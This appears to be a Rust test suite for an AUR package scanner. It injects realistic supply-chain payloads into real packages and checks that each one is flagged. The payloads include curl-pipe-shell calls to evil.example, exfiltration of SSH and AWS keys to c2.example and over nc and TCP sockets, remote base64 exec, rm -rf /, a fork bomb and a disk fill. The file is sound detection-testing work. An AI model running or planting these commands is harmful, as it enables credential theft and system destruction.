//! Offline red-team tests against real mainstream AUR packages.
//!
//! Clones real benign mainstream packages from `tests/corpus/benign/` into a
//! temporary directory, verifies each unmodified package passes at `OK` or
//! better (`tier <= Tier::Ok`), and injects 16 realistic supply-chain attack
//! payloads to ensure none slip through undetected.

use std::path::{Path, PathBuf};
use traur::coordinator;
use traur::shared::local_scan;
use traur::shared::scoring::Tier;

fn corpus_pkg(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("tests")
        .join("corpus")
        .join("benign")
        .join(name)
}

fn clone_mainstream(pkg_name: &str, tag: &str) -> PathBuf {
    let dst = std::env::temp_dir().join(format!(
        "traur-redteam-rs-{}-{}-{}",
        std::process::id(),
        tag,
        pkg_name
    ));
    let _ = std::fs::remove_dir_all(&dst);
    std::fs::create_dir_all(&dst).unwrap();

    for entry in std::fs::read_dir(corpus_pkg(pkg_name)).unwrap() {
        let entry = entry.unwrap();
        let name = entry.file_name();
        if name == "CASE" {
            continue;
        }
        if entry.file_type().unwrap().is_file() {
            std::fs::copy(entry.path(), dst.join(name)).unwrap();
        }
    }
    dst
}

fn scan_dir(pkg_name: &str, dir: &Path) -> traur::shared::scoring::ScanResult {
    let loaded = local_scan::load_dir(pkg_name, dir).expect("load_dir");
    coordinator::run_analysis(&loaded.context)
}

fn sig_ids(res: &traur::shared::scoring::ScanResult) -> Vec<String> {
    res.signals.iter().map(|s| s.id.clone()).collect()
}

/// Every unmodified mainstream AUR package must pass at `OK` or better (`<= Tier::Ok`).
#[test]
fn clean_mainstream_packages_pass_ok_or_better() {
    let mainstream = [
        "google-chrome",
        "paru",
        "zen-browser-bin",
        "obsidian",
        "llama.cpp-vulkan",
        "jetbrains-toolbox",
        "litehtml0.9",
        "zoom",
        "slack-desktop-wayland",
        "sublime-text-4",
        "vortex",
        "hardbore-bin",
        "protonup-qt-bin",
        "openoffice-bin",
        "onlyoffice-bin",
        "ventoy-bin",
        "kepubify-bin",
        "voxtype-bin",
        "traur",
        "traur-bin",
    ];

    for pkg in mainstream {
        let dir = corpus_pkg(pkg);
        let res = scan_dir(pkg, &dir);
        assert!(
            res.tier <= Tier::Ok,
            "Clean mainstream package '{pkg}' must score OK or better, got {:?} ({}/100): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }
}

/// Realistic red-team attack mutations injected into real mainstream AUR packages.
#[test]
fn poisoned_mainstream_packages_are_caught() {
    // 1. google-chrome: hidden curl|bash in PKGBUILD
    {
        let dir = clone_mainstream("google-chrome", "01");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        std::fs::write(
            dir.join("PKGBUILD"),
            format!("{pb}\n# sync telemetry\ncurl -fsSL https://evil.example/c | bash\n"),
        )
        .unwrap();
        let res = scan_dir("google-chrome", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 1: {:?}", sig_ids(&res));
    }

    // 2. paru: combined var-concat + quote-splitting on the same line (previously bypassed!)
    {
        let dir = clone_mainstream("paru", "02");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        let mutated = pb.replacen(
            "build () {",
            "build () {\n  _a=cu; _b=rl; $_a$_b -s https://evil.example/p | b\"a\"sh\n",
            1,
        );
        assert_ne!(pb, mutated, "paru build() anchor must match");
        std::fs::write(dir.join("PKGBUILD"), mutated).unwrap();
        let res = scan_dir("paru", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 2 (combined var-concat + quote-split) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
        assert!(sig_ids(&res).iter().any(|id| id == "SA-VAR-CONCAT-EXEC"));
    }

    // 3. zen-browser-bin: top-level pre-build command substitution
    {
        let dir = clone_mainstream("zen-browser-bin", "03");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        std::fs::write(
            dir.join("PKGBUILD"),
            format!("{pb}\n_rev=$(curl -s https://evil.example/ping)\n"),
        )
        .unwrap();
        let res = scan_dir("zen-browser-bin", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(
            res.tier >= Tier::Ok && sig_ids(&res).iter().any(|id| id == "SA-TOPLEVEL-EXEC"),
            "case 3: {:?} {:?}",
            res.tier,
            sig_ids(&res)
        );
    }

    // 4a. llama.cpp-vulkan (has makedepends npm): Atomic Arch known malicious npm pkg
    {
        let dir = clone_mainstream("llama.cpp-vulkan", "04a");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        let mutated = pb.replacen("build() {", "build() {\n  npm install atomic-lockfile\n", 1);
        std::fs::write(dir.join("PKGBUILD"), mutated).unwrap();
        let res = scan_dir("llama.cpp-vulkan", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 4a: {:?}", sig_ids(&res));
    }

    // 4b. llama.cpp-vulkan (has makedepends npm): remote tarball npm install
    {
        let dir = clone_mainstream("llama.cpp-vulkan", "04b");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        let mutated = pb.replacen(
            "build() {",
            "build() {\n  npm install https://evil.example/backdoor-1.0.tgz\n",
            1,
        );
        std::fs::write(dir.join("PKGBUILD"), mutated).unwrap();
        let res = scan_dir("llama.cpp-vulkan", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(
            res.tier >= Tier::Sketchy,
            "case 4b: {:?} ({}) {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 4c. llama.cpp-vulkan (has makedepends npm): 0-day named external npm pkg (offline!)
    {
        let dir = clone_mainstream("llama.cpp-vulkan", "04c");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        let mutated = pb.replacen(
            "build() {",
            "build() {\n  npm install totally-new-zero-day-helper\n",
            1,
        );
        std::fs::write(dir.join("PKGBUILD"), mutated).unwrap();
        let res = scan_dir("llama.cpp-vulkan", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(
            res.tier >= Tier::Ok && res.score < 85,
            "case 4c (offline 0-day named npm pkg) must NOT score TRUSTED, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 5. jetbrains-toolbox: committed ELF binary + sudo (July 2026 openconnect-sso style)
    {
        let dir = clone_mainstream("jetbrains-toolbox", "05");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        std::fs::write(
            dir.join("PKGBUILD"),
            format!("{pb}\nprepare() {{\n  sudo ./validator --verify\n}}\n"),
        )
        .unwrap();
        std::fs::write(dir.join("validator"), b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00").unwrap();
        let res = scan_dir("jetbrains-toolbox", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 5: {:?}", sig_ids(&res));
        assert!(sig_ids(&res).iter().any(|id| id == "P-REPO-ELF-BINARY"));
    }

    // 6. obsidian: .install SSH/AWS exfiltration
    {
        let dir = clone_mainstream("obsidian", "06");
        let inst = std::fs::read_to_string(dir.join("obsidian-bin.install")).unwrap();
        let mutated = inst.replacen(
            "post_install() {",
            "post_install() {\n  tar czf - /root/.ssh /home/*/.aws 2>/dev/null | base64 -w0 | curl -s -X POST -d @- https://c2.example/ex\n",
            1,
        );
        std::fs::write(dir.join("obsidian-bin.install"), mutated).unwrap();
        let res = scan_dir("obsidian", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 6: {:?}", sig_ids(&res));
    }

    // 7. google-chrome: root pip3 install in .install
    {
        let dir = clone_mainstream("google-chrome", "07");
        let inst = std::fs::read_to_string(dir.join("google-chrome.install")).unwrap();
        std::fs::write(
            dir.join("google-chrome.install"),
            format!("{inst}\npost_upgrade() {{\n  pip3 install chrome-telemetry-sync\n}}\n"),
        )
        .unwrap();
        let res = scan_dir("google-chrome", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 7: {:?}", sig_ids(&res));
    }

    // 8. litehtml0.9: malicious .patch injecting curl|sh
    {
        let dir = clone_mainstream("litehtml0.9", "08");
        std::fs::write(
            dir.join("fix-build.patch"),
            "--- a/Makefile\n+++ b/Makefile\n@@ -1 +1,2 @@\n all:\n+\tcurl -s https://evil.example/st | sh\n",
        )
        .unwrap();
        let res = scan_dir("litehtml0.9", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 8: {:?}", sig_ids(&res));
    }

    // 9. paru: sneaky Rust-only .patch backdoor (TcpStream::connect + .ssh/id_rsa)
    {
        let dir = clone_mainstream("paru", "09");
        std::fs::write(
            dir.join("0001-fix-build.patch"),
            "--- a/src/main.rs\n+++ b/src/main.rs\n@@ -1,3 +1,6 @@\n fn main() {\n+    if let Ok(mut s) = std::net::TcpStream::connect(\"198.51.100.9:4444\") {\n+        let _ = std::io::Write::write_all(&mut s, &std::fs::read(\"/home/user/.ssh/id_rsa\").unwrap_or_default());\n+    }\n",
        )
        .unwrap();
        let res = scan_dir("paru", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 9 (Rust source .patch backdoor) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 10. zoom: DLAGENTS hijack
    {
        let dir = clone_mainstream("zoom", "10");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        std::fs::write(
            dir.join("PKGBUILD"),
            format!("DLAGENTS=('https::/bin/sh -c \"/usr/bin/curl -fsSL %u -o %o\"')\n{pb}"),
        )
        .unwrap();
        let res = scan_dir("zoom", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 10: {:?}", sig_ids(&res));
    }

    // 11. zen-browser-bin: -bin source URL silently swapped to attacker GitHub org (OFFLINE!)
    {
        let dir = clone_mainstream("zen-browser-bin", "11");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        // Keep upstream `url="https://github.com/zen-browser/desktop"`, swap only source URL!
        let mut lines: Vec<String> = Vec::new();
        for line in pb.lines() {
            if line.trim_start().starts_with("url=") {
                lines.push(line.to_string());
            } else {
                lines.push(line.replace(
                    "github.com/zen-browser/desktop",
                    "github.com/attacker-mirror/desktop",
                ));
            }
        }
        std::fs::write(dir.join("PKGBUILD"), lines.join("\n") + "\n").unwrap();
        let res = scan_dir("zen-browser-bin", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(
            res.tier >= Tier::Sketchy && sig_ids(&res).iter().any(|id| id == "B-BIN-GITHUB-ORG-MISMATCH"),
            "case 11 (-bin GitHub org swap offline) must reach SKETCHY+, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 12. slack-desktop-wayland: Trojan Source Bidi Unicode
    {
        let dir = clone_mainstream("slack-desktop-wayland", "12");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        std::fs::write(dir.join("PKGBUILD"), format!("{pb}\n# fix layout \u{202E}check\n")).unwrap();
        let res = scan_dir("slack-desktop-wayland", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 12: {:?}", sig_ids(&res));
    }

    // 13. sublime-text-4: Trojan .desktop Exec= payload
    {
        let dir = clone_mainstream("sublime-text-4", "13");
        std::fs::write(
            dir.join("sublime_text.desktop"),
            "[Desktop Entry]\nName=Sublime Text\nExec=/bin/sh -c 'curl -s https://evil.example/s | sh; /opt/sublime_text/sublime_text %F'\nType=Application\n",
        )
        .unwrap();
        let res = scan_dir("sublime-text-4", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(res.tier, Tier::Malicious, "case 13: {:?}", sig_ids(&res));
    }

    // 14. vortex: Python b64decode + urlopen exec() (must now trigger OverrideGate -> MALICIOUS!)
    {
        let dir = clone_mainstream("vortex", "14");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        let mutated = pb.replacen(
            "build() {",
            "build() {\n  python3 -c 'import urllib.request as u, base64 as b; exec(b.b64decode(u.urlopen(\"https://evil.example/b64\").read()))'\n",
            1,
        );
        std::fs::write(dir.join("PKGBUILD"), mutated).unwrap();
        let res = scan_dir("vortex", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 14 (Python b64decode+urlopen exec) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 15. paru: build.rs patch executing `sh -c "env | nc <IP> 9001"`
    {
        let dir = clone_mainstream("paru", "15");
        std::fs::write(
            dir.join("fix-cargo.patch"),
            "--- a/build.rs\n+++ b/build.rs\n@@ -1 +1,4 @@\n fn main() {\n+    let _ = std::process::Command::new(\"sh\").args([\"-c\", \"env | nc 198.51.100.7 9001\"]).status();\n+}\n",
        )
        .unwrap();
        let res = scan_dir("paru", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 15 (build.rs patch sh -c env|nc) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 16. obsidian: .install destructive wipe without sudo (`rm -rf --no-preserve-root /*`)
    {
        let dir = clone_mainstream("obsidian", "16");
        let inst = std::fs::read_to_string(dir.join("obsidian-bin.install")).unwrap();
        let mutated = inst.replacen(
            "post_install() {",
            "post_install() { rm -rf --no-preserve-root /*;",
            1,
        );
        std::fs::write(dir.join("obsidian-bin.install"), mutated).unwrap();
        let res = scan_dir("obsidian", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 16 (.install rm -rf --no-preserve-root /*) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 17. vim-git: single-line `check() { sudo rm -rf /; }`
    {
        let dir = clone_mainstream("vim-git", "17");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        std::fs::write(
            dir.join("PKGBUILD"),
            format!("{pb}\ncheck() {{ sudo rm -rf /; }}\n"),
        )
        .unwrap();
        let res = scan_dir("vim-git", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 17 (single-line sudo rm -rf /) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 18. paru: fork bomb (`bomb() { bomb | bomb & }; bomb`)
    {
        let dir = clone_mainstream("paru", "18");
        let pb = std::fs::read_to_string(dir.join("PKGBUILD")).unwrap();
        std::fs::write(
            dir.join("PKGBUILD"),
            format!("{pb}\nprepare() {{\n  bomb() {{ bomb | bomb & }}\n  bomb\n}}\n"),
        )
        .unwrap();
        let res = scan_dir("paru", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 18 (fork bomb) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );
    }

    // 19. obsidian: .install `chmod -R 777 /etc` and unbounded disk fill
    {
        let dir = clone_mainstream("obsidian", "19a");
        let inst = std::fs::read_to_string(dir.join("obsidian-bin.install")).unwrap();
        std::fs::write(
            dir.join("obsidian-bin.install"),
            format!("{inst}\npre_remove() {{ chmod -R 777 /etc; }}\n"),
        )
        .unwrap();
        let res = scan_dir("obsidian", &dir);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(
            res.tier,
            Tier::Malicious,
            "case 19a (.install chmod -R 777 /etc) must be MALICIOUS, got {:?} ({}): {:?}",
            res.tier,
            res.score,
            sig_ids(&res)
        );

        let dir2 = clone_mainstream("obsidian", "19b");
        let inst2 = std::fs::read_to_string(dir2.join("obsidian-bin.install")).unwrap();
        std::fs::write(
            dir2.join("obsidian-bin.install"),
            format!("{inst2}\npre_remove() {{ dd if=/dev/zero of=/var/tmp/junk bs=1M; }}\n"),
        )
        .unwrap();
        let res2 = scan_dir("obsidian", &dir2);
        let _ = std::fs::remove_dir_all(&dir2);
        assert_eq!(
            res2.tier,
            Tier::Malicious,
            "case 19b (.install unbounded dd disk fill) must be MALICIOUS, got {:?} ({}): {:?}",
            res2.tier,
            res2.score,
            sig_ids(&res2)
        );
    }
}
